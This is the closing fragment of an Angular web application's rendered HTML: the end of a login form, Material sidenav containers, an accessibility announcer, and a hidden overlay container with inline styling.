                          </button></div>
                      </div>
                    </div>
                  </form><!---->
                  <div _ngcontent-ieb-c9="" class="ng-tns-c9-2"><!----></div><!---->
                </div>
              </div><!---->
            </app-login>
          </div>
        </mat-sidenav-content>
      </mat-sidenav-container></div>
  </app-root>
 <div class="cdk-live-announcer-element cdk-visually-hidden" aria-atomic="true" aria-live="polite"></div>

  <div
    style="visibility: hidden; position: absolute; width: 100%; top: -10000px; left: 0px; right: 0px; transition: visibility linear 0.3s, opacity 0.3s linear; opacity: 0;">
    <div
      style="width: 100%; height: 100%; position: fixed; top: 0px; left: 0px; z-index: 2000000000; background-color: rgb(255, 255, 255); opacity: 0.5;">
    </div>
    <div
      style="margin: 0px auto; top: 0px; left: 0px; right: 0px; position: fixed; border: 1px solid rgb(204, 204, 204); z-index: 2000000000; background-color: rgb(255, 255, 255);">
    </div>
  </div>
</body>

</html>